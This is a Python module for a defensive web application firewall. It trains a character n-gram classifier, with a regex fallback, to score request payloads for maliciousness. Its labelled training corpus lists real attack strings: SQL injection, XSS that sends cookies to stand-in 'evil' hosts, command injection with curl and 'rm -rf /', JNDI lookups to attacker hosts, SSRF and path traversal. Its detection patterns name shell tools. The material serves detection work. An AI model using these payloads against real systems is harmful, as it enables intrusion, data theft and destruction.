"""AI WAF: a supervised request-payload maliciousness classifier.

Signature and rule-based firewalls catch *known* patterns but miss obfuscated
or lightly mutated variants. This module adds a small supervised model that
scores the **shape** of a request payload (character n-grams) rather than
matching fixed strings, so a mutated injection still scores high even when it
evades a specific signature. It is advisory by default: the score supplements
the deterministic WAF, and the operator decides whether a high score blocks or
is only recorded.

Two implementations, selected automatically:

* **ML** - when scikit-learn is installed, a character (2-5)-gram
  ``HashingVectorizer`` feeds a ``LogisticRegression`` (balanced classes). The model
  is trained on the labelled corpus in :func:`labeled_corpus`, evaluated on a
  held-out split, and persisted with ``joblib`` beside a JSON *model card*
  that records the version, a SHA-256 of the artefact, and the held-out
  precision, recall and F1.
* **Lexical fallback** - without scikit-learn, or before any model is trained,
  a transparent weighted-token scorer over known attack families returns an
  explainable score. The platform therefore always produces a score and never
  hard-depends on the ML stack.

Everything here is *advisory*: scoring never blocks on its own. Blocking stays
a deterministic decision taken in the data plane from the operator's chosen
mode and threshold.
"""
from __future__ import annotations

import hashlib
import json
import math
import os
import re
import time
from dataclasses import asdict, dataclass, field
from urllib.parse import unquote_plus

try:  # optional, declared in requirements.txt
    import joblib
    import numpy as np
    from sklearn.feature_extraction.text import HashingVectorizer
    from sklearn.linear_model import LogisticRegression
    from sklearn.pipeline import Pipeline
    HAVE_ML = True
except Exception:  # pragma: no cover
    HAVE_ML = False

POINTER = "waf-current.json"

# --------------------------------------------------------------------------- #
# Transparent lexical fallback: weighted token families. Used when scikit-learn
# is absent or no model is trained yet. Weights are summed and squashed to 0..1.
# --------------------------------------------------------------------------- #
_LEXICAL: list[tuple[str, float]] = [
    (r"\bunion\b.{0,20}\bselect\b", 3.0),
    (r"\bselect\b.{0,40}\bfrom\b", 1.6),
    (r"\bor\b\s+['\"]?\d+['\"]?\s*=\s*['\"]?\d+", 2.4),      # or 1=1
    (r"'\s*(or|and)\s+'?\d", 2.0),
    (r"\b(sleep|benchmark|pg_sleep|waitfor\s+delay)\s*\(", 2.2),
    (r"--\s|#\s*$|/\*.*\*/", 1.0),
    (r"<script\b|</script>|javascript:", 2.6),              # XSS
    (r"on(error|load|mouseover|focus)\s*=", 2.0),
    (r"<img\b.{0,40}=|<svg\b.{0,40}on", 1.6),
    (r"\.\./|\.\.\\|%2e%2e%2f", 2.2),                       # traversal
    (r"/etc/passwd|/proc/self|boot\.ini", 2.4),
    (r";\s*(cat|ls|id|whoami|curl|wget|nc|bash|sh)\b", 2.4),  # cmd injection
    (r"\$\(|\|\s*(cat|id|whoami)|`.*`", 1.8),
    (r"\{\{.*\}\}|\$\{.*\}", 1.6),                          # template / SSTI
    (r"\b(file|gopher|dict|ftp)://|169\.254\.169\.254", 2.0),  # SSRF
    (r"%00|\x00", 1.4),                                     # null byte
    (r"\bexec\b|xp_cmdshell|information_schema", 1.8),
]
_LEXICAL_RX = [(re.compile(p, re.I | re.S), w) for p, w in _LEXICAL]


def _lexical_score(text: str) -> tuple[float, list[str]]:
    """Return (score 0..1, matched family descriptions) - fully explainable."""
    total, hits = 0.0, []
    for rx, w in _LEXICAL_RX:
        if rx.search(text):
            total += w
            hits.append(rx.pattern.split("\\b")[0][:24])
    # logistic squash so a few strong hits approach but never reach 1.0
    score = 1.0 / (1.0 + math.exp(-(total - 2.2)))
    return round(score, 3), hits[:6]


# --------------------------------------------------------------------------- #
# Payload extraction
# --------------------------------------------------------------------------- #
def payload_text(method: str, path: str, args: list[tuple[str, str]],
                 body_snippet: str = "") -> str:
    """Build the single string the classifier scores from a request."""
    parts = [method or "", unquote_plus(path or "")]
    for k, v in (args or []):
        parts.append(unquote_plus(str(k)))
        parts.append(unquote_plus(str(v)))
    if body_snippet:
        parts.append(unquote_plus(body_snippet[:2000]))
    return " ".join(p for p in parts if p).strip()


# --------------------------------------------------------------------------- #
# Labelled corpus (real attack strings vs realistic benign traffic)
# --------------------------------------------------------------------------- #
_MALICIOUS = [
    "q=1' OR '1'='1' UNION SELECT username,password FROM users--",
    "id=1; DROP TABLE users;--",
    "name=admin'--",
    "search=1 UNION SELECT null,version(),null",
    "user=admin' OR 1=1#",
    "q=<script>alert(document.cookie)</script>",
    "comment=<img src=x onerror=alert(1)>",
    "name=<svg/onload=alert(1)>",
    "redirect=javascript:alert(1)",
    "file=../../../../etc/passwd",
    "path=..%2f..%2f..%2fetc%2fpasswd",
    "page=/proc/self/environ",
    "cmd=; cat /etc/passwd",
    "host=127.0.0.1; whoami",
    "ping=8.8.8.8 | id",
    "input=$(curl http://evil.example/x)",
    "tpl={{7*7}}",
    "name=${jndi:ldap://evil.example/a}",
    "url=http://169.254.169.254/latest/meta-data/",
    "img=file:///etc/passwd",
    "q=1' AND SLEEP(5)--",
    "id=1' WAITFOR DELAY '0:0:5'--",
    "q=' OR '1'='1' /*",
    "data=%27%20OR%201%3D1--",
    "search=\" onmouseover=\"alert(1)",
    "q=<iframe src=javascript:alert(1)>",
    "x=1 UNION ALL SELECT table_name FROM information_schema.tables",
    "u=../../windows/win.ini",
    "q=admin'/**/OR/**/'1'='1",
    "payload=<body onload=alert(1)>",
    "c=`id`",
    "q=0x27206f7220313d31",
    "login=' OR ''='",
    "term=1;SELECT pg_sleep(10)",
    "n=<script>fetch('//evil/'+document.cookie)</script>",
    "q=exec xp_cmdshell('dir')",
    "id=99 OR 1=1",
    "q=1)) UNION SELECT 1,2,3--",
    "search='; EXEC sp_executesql--",
    "name=test\" OR \"\"=\"",
    "q=<script>document.location='http://evil/'+document.cookie</script>",
    "p=<a href=\"javascript:alert(1)\">x</a>",
    "x=data:text/html;base64,PHNjcmlwdD4=",
    "file=....//....//....//etc/passwd",
    "q=%2e%2e%2f%2e%2e%2fetc%2fshadow",
    "cmd=`cat /etc/shadow`",
    "host=localhost && rm -rf /",
    "ip=127.0.0.1$(whoami)",
    "lookup=${jndi:rmi://attacker/x}",
    "render={{config.items()}}",
    "ssti=#{7*7}",
    "url=gopher://127.0.0.1:6379/_INFO",
    "fetch=http://[::1]:8080/admin",
    "q=1 PROCEDURE ANALYSE(EXTRACTVALUE(1,CONCAT(0x7e,version())),1)",
    "username=admin' #",
    "q=<input onfocus=alert(1) autofocus>",
    "token=' UNION/**/SELECT/**/NULL,table_name/**/FROM/**/information_schema.tables--",
    "a=1';WAITFOR DELAY '00:00:05'--",
    "load=php://filter/convert.base64-encode/resource=index.php",
    "q=<details open ontoggle=alert(1)>",
]
_BENIGN = [
    "q=network security best practices",
    "search=zero trust architecture",
    "name=Fatima Al-Sayed",
    "email=user@example.com",
    "page=2",
    "sort=created_at&order=desc",
    "id=4821",
    "category=firewalls&limit=20",
    "comment=Great article, thanks for sharing!",
    "city=Kuala Lumpur&country=Malaysia",
    "product=wireless router&price=120",
    "query=how to configure HTTPS",
    "date=2026-03-15&range=weekly",
    "title=Quarterly compliance review",
    "username=john_doe&remember=true",
    "tag=incident-response",
    "q=OWASP top ten 2021",
    "lang=ar&theme=dark",
    "address=12 Jalan Ampang, 50450",
    "phone=+60123456789",
    "message=Please schedule a meeting for Tuesday",
    "filter=status:open&assignee:me",
    "note=Renewed the TLS certificate today",
    "search=prometheus grafana dashboard",
    "amount=250.00&currency=MYR",
    "q=kubernetes helm chart example",
    "feedback=The dashboard loads quickly now",
    "keyword=anomaly detection",
    "org=demo-bank&app=portal",
    "subject=Welcome to the platform",
    "description=Monthly backup completed successfully",
    "q=what is a merkle tree",
    "name=Acme Corporation",
    "role=analyst&active=true",
    "path=/reports/monthly/summary",
    "q=siem log forwarding setup",
    "q=best laptops under 3000 MYR",
    "comment=I selected the premium plan from the dropdown",
    "name=O'Brien&title=Manager",
    "search=union station opening hours",
    "note=The order was shipped from the warehouse",
    "q=how does TLS 1.3 handshake work",
    "address=Block C, Level 2, Cyberjaya",
    "subject=Meeting notes and action items",
    "q=python list comprehension tutorial",
    "feedback=Loading time improved after the update",
    "q=difference between http and https",
    "name=Dr. Sarah Lee&department=IT",
    "message=Please review the attached report",
    "q=recommended books on cryptography",
    "tags=networking,security,cloud",
    "q=weather forecast Kuala Lumpur tomorrow",
    "title=Annual general meeting 2026",
    "search=how to select a good password manager",
    "q=restaurant reservation for four people",
    "content=We discussed the union of both datasets",
    "note=Script for the onboarding session is ready",
]


def labeled_corpus() -> tuple[list[str], list[int]]:
    """Return (texts, labels): 1 = malicious, 0 = benign."""
    texts = list(_MALICIOUS) + list(_BENIGN)
    labels = [1] * len(_MALICIOUS) + [0] * len(_BENIGN)
    return texts, labels


@dataclass
class WafModelCard:
    version: str
    algo: str
    trained_at: float
    n_samples: int
    n_malicious: int
    n_benign: int
    sha256: str
    precision: float
    recall: float
    f1: float
    accuracy: float
    threshold: float
    history: list = field(default_factory=list)


def _build_pipeline() -> "Pipeline":
    return Pipeline([
        ("vec", HashingVectorizer(analyzer="char_wb", ngram_range=(2, 5),
                                  n_features=2 ** 16, alternate_sign=False, norm="l2")),
        ("clf", LogisticRegression(C=12.0, class_weight="balanced", max_iter=2000, random_state=7)),
    ])


def _stratified_split(n_by_label: dict, test_frac: float, seed: int = 7):
    """Return (train_idx, test_idx) taking test_frac from EACH class."""
    rng = np.random.RandomState(seed)
    tr, te = [], []
    for _, idxs in n_by_label.items():
        idxs = list(idxs)
        rng.shuffle(idxs)
        k = max(1, int(round(len(idxs) * test_frac)))
        te += idxs[:k]
        tr += idxs[k:]
    rng.shuffle(tr)
    rng.shuffle(te)
    return tr, te


class PayloadClassifier:
    """Supervised request-payload scorer with a lexical fallback."""

    def __init__(self, path: str | None = None, threshold: float = 0.75):
        self.dir = path or os.getenv("AEGIS_WAF_MODEL_DIR") or os.path.join(os.getcwd(), ".aegis-models")
        self.threshold = float(threshold)
        self._pipe = None
        self.card: WafModelCard | None = None
        if HAVE_ML:
            try:
                os.makedirs(self.dir, exist_ok=True)
            except OSError:  # pragma: no cover
                pass
            self.load()

    @property
    def available(self) -> bool:
        return HAVE_ML

    @property
    def ready(self) -> bool:
        return self._pipe is not None and self.card is not None

    def _pointer_path(self) -> str:
        return os.path.join(self.dir, POINTER)

    # ------------------------------------------------------------------ persistence
    def load(self) -> bool:
        if not HAVE_ML:
            return False
        try:
            with open(self._pointer_path(), encoding="utf-8") as fh:
                ptr = json.load(fh)
            card = WafModelCard(**ptr["card"])
            self._pipe = joblib.load(os.path.join(self.dir, f"wafmodel-{card.version}.joblib"))
            self.card = card
            self.threshold = card.threshold
            return True
        except (OSError, KeyError, ValueError, TypeError):
            return False

    def train(self, texts: list[str] | None = None, labels: list[int] | None = None,
              *, actor: str = "system", test_frac: float = 0.25) -> WafModelCard:
        """Fit on a stratified split, record held-out metrics, then refit on all data."""
        if not HAVE_ML:
            raise RuntimeError("scikit-learn/joblib not installed")
        if texts is None or labels is None:
            texts, labels = labeled_corpus()
        if len(set(labels)) < 2 or len(texts) < 12:
            raise ValueError("need both classes and at least 12 samples")
        y = np.asarray(labels)
        by_label: dict = {}
        for i, lab in enumerate(labels):
            by_label.setdefault(int(lab), []).append(i)
        tr, te = _stratified_split(by_label, test_frac)
        Xtr = [texts[i] for i in tr]
        Xte = [texts[i] for i in te]
        pipe = _build_pipeline()
        pipe.fit(Xtr, y[tr])
        pred = pipe.predict(Xte)
        yte = y[te]
        tp = int(((pred == 1) & (yte == 1)).sum())
        fp = int(((pred == 1) & (yte == 0)).sum())
        fn = int(((pred == 0) & (yte == 1)).sum())
        tn = int(((pred == 0) & (yte == 0)).sum())
        precision = tp / (tp + fp) if (tp + fp) else 0.0
        recall = tp / (tp + fn) if (tp + fn) else 0.0
        f1 = 2 * precision * recall / (precision + recall) if (precision + recall) else 0.0
        accuracy = (tp + tn) / max(1, len(yte))
        # final model on the full corpus for serving
        final = _build_pipeline()
        final.fit(texts, y)
        version = time.strftime("%Y%m%d-%H%M%S", time.gmtime()) + "-" + os.urandom(2).hex()
        path = os.path.join(self.dir, f"wafmodel-{version}.joblib")
        joblib.dump(final, path)
        sha = hashlib.sha256(open(path, "rb").read()).hexdigest()
        history = ([self.card.version] + (self.card.history or []))[:20] if self.card else []
        card = WafModelCard(
            version=version, algo="char(2-5)-gram HashingVectorizer + LogisticRegression", trained_at=time.time(),
            n_samples=len(texts), n_malicious=int((y == 1).sum()), n_benign=int((y == 0).sum()),
            sha256=sha, precision=round(precision, 3), recall=round(recall, 3), f1=round(f1, 3),
            accuracy=round(accuracy, 3), threshold=self.threshold, history=history)
        tmp = self._pointer_path() + ".tmp"
        with open(tmp, "w", encoding="utf-8") as fh:
            json.dump({"card": asdict(card), "trained_by": actor}, fh)
        os.replace(tmp, self._pointer_path())
        self._pipe, self.card = final, card
        return card

    # ------------------------------------------------------------------ inference
    def score(self, text: str) -> float:
        """Probability-like maliciousness score in 0..1 (ML if trained, else lexical)."""
        if not text:
            return 0.0
        if self.ready:
            try:
                p = self._pipe.predict_proba([text])[0]
                # class order follows the fitted labels; take P(class==1)
                classes = list(self._pipe.named_steps["clf"].classes_)
                return round(float(p[classes.index(1)]), 3)
            except Exception:  # pragma: no cover - fall back on any inference error
                pass
        return _lexical_score(text)[0]

    def assess(self, text: str) -> dict:
        """Full advisory verdict: score, whether it crosses the threshold, and a reason."""
        s = self.score(text)
        _, hits = _lexical_score(text)
        engine = "ml" if self.ready else "lexical"
        return {"score": s, "flagged": s >= self.threshold, "engine": engine,
                "indicators": hits, "threshold": self.threshold}

    def info(self) -> dict:
        base = {"available": self.available, "ready": self.ready, "engine": "ml" if self.ready else "lexical",
                "model_dir": self.dir, "threshold": self.threshold}
        if self.card:
            base["card"] = asdict(self.card)
        return base
